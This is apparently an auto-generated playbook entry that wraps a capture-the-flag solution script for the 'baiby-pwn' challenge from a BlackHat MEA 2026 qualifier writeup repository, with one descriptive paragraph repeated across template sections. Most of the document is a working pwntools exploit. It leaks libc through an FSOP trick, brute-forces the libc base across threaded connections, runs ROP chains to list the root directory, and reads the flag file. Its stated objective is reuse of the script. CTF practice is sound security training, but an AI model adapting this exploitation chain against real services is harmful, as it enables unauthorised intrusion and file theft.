# solution

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A158479A795831EA`
> Repository: silentzer0/BlackHat-MEA-Quals-2026-Writeups
> Original path: pwn/baiby-pwn/solution/exploit.py
> Source: https://github.com/silentzer0/BlackHat-MEA-Quals-2026-Writeups/blob/5d4a24c41fa92d292ebdf54de5c030b1b0e54f78/pwn/baiby-pwn/solution/exploit.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** Unknown
**Difficulty:** 

## Description

baiby-pwn end-to-end against the real service.

Leak libc with the one-nibble FSOP trick (fsop.py), then reuse solve.py's ROP
stage.  The flag file is /flag-.txt, so the name has to be
discovered first: MODE=list swaps read() for getdents64() in the chain and
dumps /, MODE=flag then opens the name it found.

Each connection is an independent 1/16 guess at bits 12..15 of the libc base,
so run a pool of them and stop at the first that comes back.

## Concept

baiby-pwn end-to-end against the real service.

Leak libc with the one-nibble FSOP trick (fsop.py), then reuse solve.py's ROP
stage.  The flag file is /flag-.txt, so the name has to be
discovered first: MODE=list swaps read() for getdents64() in the chain and
dumps /, MODE=flag then opens the name it found.

Each connection is an independent 1/16 guess at bits 12..15 of the libc base,
so run a pool of them and stop at the first that comes back.

## Objective

Use the documented solution script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solution
- binary_exploitation
- Python

## Tools

python, pwntools, file

## Phases

### analysis: Review the documented script

baiby-pwn end-to-end against the real service.

Leak libc with the one-nibble FSOP trick (fsop.py), then reuse solve.py's ROP
stage.  The flag file is /flag-.txt, so the name has to be
discovered first: MODE=list swaps read() for getdents64() in the chain and
dumps /, MODE=flag then opens the name it found.

Each connection is an independent 1/16 guess at bits 12..15 of the libc base,
so run a pool of them and stop at the first that comes back.

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solution

Run the documented solution script with challenge-specific values.

```python
#!/usr/bin/env python3
"""baiby-pwn end-to-end against the real service.

Leak libc with the one-nibble FSOP trick (fsop.py), then reuse solve.py's ROP
stage.  The flag file is /flag-.txt, so the name has to be
discovered first: MODE=list swaps read() for getdents64() in the chain and
dumps /, MODE=flag then opens the name it found.

Each connection is an independent 1/16 guess at bits 12..15 of the libc base,
so run a pool of them and stop at the first that comes back.
"""
from pwn import *
from concurrent.futures import ThreadPoolExecutor
import sys
import threading

import solve
import fsop
import listdir

FOUND = threading.Event()
LOCK = threading.Lock()
RESULT = {}

def attempt(nibble, mode, flag_path):
    if FOUND.is_set():
        return
    # pwntools' context is thread-local and worker threads start out as i386,
    # which silently makes flat() emit 4-byte words -- every ROP chain and the
    # fake FILE would be built 32-bit.  Pin it per worker.
    context.update(arch="amd64", bits=64, endian="little", os="linux",
                   log_level="error")
    io = solve.start()
    try:
        libc_base = fsop.leak_libc(io, nibble)
        print(f"[+] leak: libc base {libc_base:#x} (nibble {nibble:#x})", flush=True)
        if mode == "list":
            names = listdir.parse_dents(listdir.list_dir(io, libc_base, b"/\0"))
            payload = ("list", libc_base, names)
        else:
            payload = ("flag", libc_base,
                       solve.open_read_write(io, libc_base, flag_path))
        with LOCK:
            if not RESULT:
                RESULT.update(payload=payload)
                FOUND.set()
    except Exception as exc:
        if args.VERBOSE:
            print(f"[.] nibble {nibble:#x}: {exc}", flush=True)
        elif "libc_base" in dir():
            print(f"[!] post-leak stage failed: {exc!r}", flush=True)
    finally:
        try:
            io.close()
        except Exception:
            pass

def run(mode="list", flag_path=None, workers=12, tries=256):
    with ThreadPoolExecutor(max_workers=workers) as pool:
        futures = [pool.submit(attempt, i % 16, mode, flag_path)
                   for i in range(tries)]
        for done, fut in enumerate(futures, 1):
            fut.result()
            if FOUND.is_set():
                break
            if done % 32 == 0:
                log.info(f"{done}/{tries} attempts")
    return RESULT.get("payload")

def reset():
    FOUND.clear()
    RESULT.clear()

def main():
    workers = int(args.WORKERS or 6)
    tries = int(args.TRIES or 96)
    mode = args.MODE or "auto"

    path = args.FLAGPATH or args.PATH or None   # FLAGPATH avoids shadowing $PATH
    if path is None and mode in ("auto", "list"):
        out = run("list", None, workers, tries)
        if out is None:
            log.failure("could not enumerate / -- is the service up?")
            return 1
        _, base, names = out
        log.success(f"libc base {base:#x}")
        print("[+] entries:", names)
        hits = [n for n in names if n.lower().startswith("flag")]
        if not hits:
            log.failure("no flag-looking entry in /")
            return 1
        path = "/" + hits[0]
        print("[+] flag file:", path)
        if mode == "list":
            return 0
        reset()

    out = run("flag", path.encode() + b"\0", workers, tries)
    if out is None:
        log.failure("could not read the flag file")
        return 1
    _, base, flag = out
    log.success(f"libc base {base:#x}")
    print("[+] FLAG:", flag.decode())
    return 0

if __name__ == "__main__":
    context.log_level = "error"
    sys.exit(main())
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `silentzer0/BlackHat-MEA-Quals-2026-Writeups`
- Path: `pwn/baiby-pwn/solution/exploit.py`
- Commit: `5d4a24c41fa92d292ebdf54de5c030b1b0e54f78`
- URL: https://github.com/silentzer0/BlackHat-MEA-Quals-2026-Writeups/blob/5d4a24c41fa92d292ebdf54de5c030b1b0e54f78/pwn/baiby-pwn/solution/exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
